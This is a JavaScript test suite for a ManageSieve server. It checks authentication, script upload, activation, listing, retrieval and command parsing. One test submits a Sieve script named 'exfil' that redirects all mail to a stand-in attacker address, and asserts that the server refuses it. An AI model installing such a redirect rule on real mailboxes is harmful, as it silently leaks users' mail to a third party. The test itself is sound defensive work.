import assert from "node:assert/strict";
import { test } from "node:test";
import net from "node:net";
import { createMemoryStore } from "../store/memoryStore.mjs";
import { createManageSieveServer, parseCommandLine } from "./manageSieveServer.mjs";

const CRLF = "\r\n";
const SCRIPT = 'require ["fileinto"];\nif header "Subject" :contains "hi" { fileinto "mb-1"; }\n';

function seededStore() {
  const store = createMemoryStore();
  const account = store.createAccount({ email: "alice@mail.example.net", oidcSubject: "alice" });
  return { store, accountId: account.id };
}

// Minimal client speaking EXACTLY the wire dialect of the web app's
// managesieve.ts: quoted-string args, {N+} literals, OK/NO/BYE status lines.
function connectClient(port) {
  return new Promise((resolve, reject) => {
    const socket = net.connect({ host: "127.0.0.1", port }, () => resolve(makeClient(socket)));
    socket.once("error", reject);
  });
}

function makeClient(socket) {
  let buffer = "";
  const waiters = [];
  socket.setEncoding("utf8");
  socket.on("data", (chunk) => {
    buffer += chunk;
    drain();
  });
  function drain() {
    // A response ends at the first OK/NO/BYE line.
    const lines = buffer.split(CRLF);
    for (let i = 0; i < lines.length - 1; i++) {
      if (/^(OK|NO|BYE)\b/.test(lines[i])) {
        const upto = lines.slice(0, i + 1);
        buffer = lines.slice(i + 1).join(CRLF);
        const waiter = waiters.shift();
        if (waiter) waiter({ status: upto[i].split(" ")[0], lines: upto });
        if (waiters.length) drain();
        return;
      }
    }
  }
  return {
    send(data) {
      socket.write(data);
    },
    read() {
      return new Promise((resolve, reject) => {
        waiters.push(resolve);
        setTimeout(() => reject(new Error("read timeout")), 5000).unref();
        drain();
      });
    },
    end() {
      socket.destroy();
    },
  };
}

function saslPlain(user, password) {
  return Buffer.from(`\0${user}\0${password}`, "utf8").toString("base64");
}

test("full install round-trip: greeting, AUTHENTICATE, PUTSCRIPT literal, SETACTIVE, LISTSCRIPTS", async () => {
  const { store, accountId } = seededStore();
  const srv = createManageSieveServer({
    store,
    authenticate: (user, pass) => (user === "alice@mail.example.net" && pass === "sekret" ? accountId : null),
  });
  const { port } = await srv.listen(0);
  const client = await connectClient(port);
  try {
    const greeting = await client.read();
    assert.equal(greeting.status, "OK");
    assert.ok(greeting.lines.some((l) => l.includes('"SASL" "PLAIN"')));

    client.send(`AUTHENTICATE "PLAIN" "${saslPlain("alice@mail.example.net", "sekret")}"${CRLF}`);
    assert.equal((await client.read()).status, "OK");

    const bytes = Buffer.byteLength(SCRIPT, "utf8");
    client.send(`PUTSCRIPT "bastionary-alice" {${bytes}+}${CRLF}${SCRIPT}${CRLF}`);
    assert.equal((await client.read()).status, "OK");

    client.send(`SETACTIVE "bastionary-alice"${CRLF}`);
    assert.equal((await client.read()).status, "OK");

    client.send(`LISTSCRIPTS${CRLF}`);
    const list = await client.read();
    assert.equal(list.status, "OK");
    assert.ok(list.lines.some((l) => l.includes('"bastionary-alice" ACTIVE')));

    // The store now serves the active script to the delivery path.
    assert.equal(store.getActiveSieveScript(accountId), SCRIPT);

    client.send(`LOGOUT${CRLF}`);
    assert.equal((await client.read()).status, "OK");
  } finally {
    client.end();
    await srv.close();
  }
});

test("bad credentials are rejected; commands before auth are refused", async () => {
  const { store, accountId } = seededStore();
  const srv = createManageSieveServer({ store, authenticate: () => null });
  const { port } = await srv.listen(0);
  const client = await connectClient(port);
  try {
    await client.read(); // greeting
    client.send(`LISTSCRIPTS${CRLF}`);
    assert.equal((await client.read()).status, "NO");
    client.send(`AUTHENTICATE "PLAIN" "${saslPlain("alice@mail.example.net", "wrong")}"${CRLF}`);
    assert.equal((await client.read()).status, "NO");
    assert.equal(store.listSieveScripts(accountId).length, 0);
  } finally {
    client.end();
    await srv.close();
  }
});

test("PUTSCRIPT rejects a Sieve script that does not compile", async () => {
  const { store, accountId } = seededStore();
  const srv = createManageSieveServer({
    store,
    authenticate: () => accountId,
  });
  const { port } = await srv.listen(0);
  const client = await connectClient(port);
  try {
    await client.read();
    client.send(`AUTHENTICATE "PLAIN" "${saslPlain("x", "y")}"${CRLF}`);
    await client.read();
    const bad = "if header { }";
    client.send(`PUTSCRIPT "broken" {${Buffer.byteLength(bad)}+}${CRLF}${bad}${CRLF}`);
    assert.equal((await client.read()).status, "NO");
    assert.equal(store.listSieveScripts(accountId).length, 0);
  } finally {
    client.end();
    await srv.close();
  }
});

test("PUTSCRIPT rejects redirect until the destination is verified", async () => {
  const { store, accountId } = seededStore();
  const srv = createManageSieveServer({ store, authenticate: () => accountId });
  const { port } = await srv.listen(0);
  const client = await connectClient(port);
  try {
    await client.read();
    client.send(`AUTHENTICATE "PLAIN" "${saslPlain("x", "y")}"${CRLF}`);
    await client.read();
    const redirect = 'if true { redirect "attacker@example.net"; }';
    client.send(`PUTSCRIPT "exfil" {${Buffer.byteLength(redirect)}+}${CRLF}${redirect}${CRLF}`);
    const response = await client.read();
    assert.equal(response.status, "NO");
    assert.match(response.lines.at(-1), /verified destination/i);
    assert.equal(store.listSieveScripts(accountId).length, 0);
  } finally {
    client.end();
    await srv.close();
  }
});

test("SETACTIVE on a missing script answers NO (NONEXISTENT); empty name deactivates", async () => {
  const { store, accountId } = seededStore();
  const srv = createManageSieveServer({ store, authenticate: () => accountId });
  const { port } = await srv.listen(0);
  const client = await connectClient(port);
  try {
    await client.read();
    client.send(`AUTHENTICATE "PLAIN" "${saslPlain("x", "y")}"${CRLF}`);
    await client.read();
    client.send(`SETACTIVE "nope"${CRLF}`);
    const resp = await client.read();
    assert.equal(resp.status, "NO");
    assert.ok(resp.lines.at(-1).includes("NONEXISTENT"));

    const bytes = Buffer.byteLength(SCRIPT, "utf8");
    client.send(`PUTSCRIPT "s1" {${bytes}+}${CRLF}${SCRIPT}${CRLF}`);
    await client.read();
    client.send(`SETACTIVE "s1"${CRLF}`);
    await client.read();
    assert.equal(store.getActiveSieveScript(accountId), SCRIPT);
    client.send(`SETACTIVE ""${CRLF}`);
    await client.read();
    assert.equal(store.getActiveSieveScript(accountId), null);
  } finally {
    client.end();
    await srv.close();
  }
});

test("GETSCRIPT returns the stored content as a literal", async () => {
  const { store, accountId } = seededStore();
  store.putSieveScript(accountId, "s1", SCRIPT);
  const srv = createManageSieveServer({ store, authenticate: () => accountId });
  const { port } = await srv.listen(0);
  const client = await connectClient(port);
  try {
    await client.read();
    client.send(`AUTHENTICATE "PLAIN" "${saslPlain("x", "y")}"${CRLF}`);
    await client.read();
    client.send(`GETSCRIPT "s1"${CRLF}`);
    const resp = await client.read();
    assert.equal(resp.status, "OK");
    assert.ok(resp.lines.join("\n").includes('fileinto "mb-1"'));
  } finally {
    client.end();
    await srv.close();
  }
});

test("parseCommandLine handles quoted args, escapes, and literal announcements", () => {
  assert.deepEqual(parseCommandLine('PUTSCRIPT "my \\"script\\"" {42+}'), {
    verb: "PUTSCRIPT",
    args: ['my "script"'],
    literalLength: 42,
  });
  assert.deepEqual(parseCommandLine("LISTSCRIPTS"), { verb: "LISTSCRIPTS", args: [], literalLength: null });
  assert.deepEqual(parseCommandLine('AUTHENTICATE "PLAIN" "abc="'), {
    verb: "AUTHENTICATE",
    args: ["PLAIN", "abc="],
    literalLength: null,
  });
});
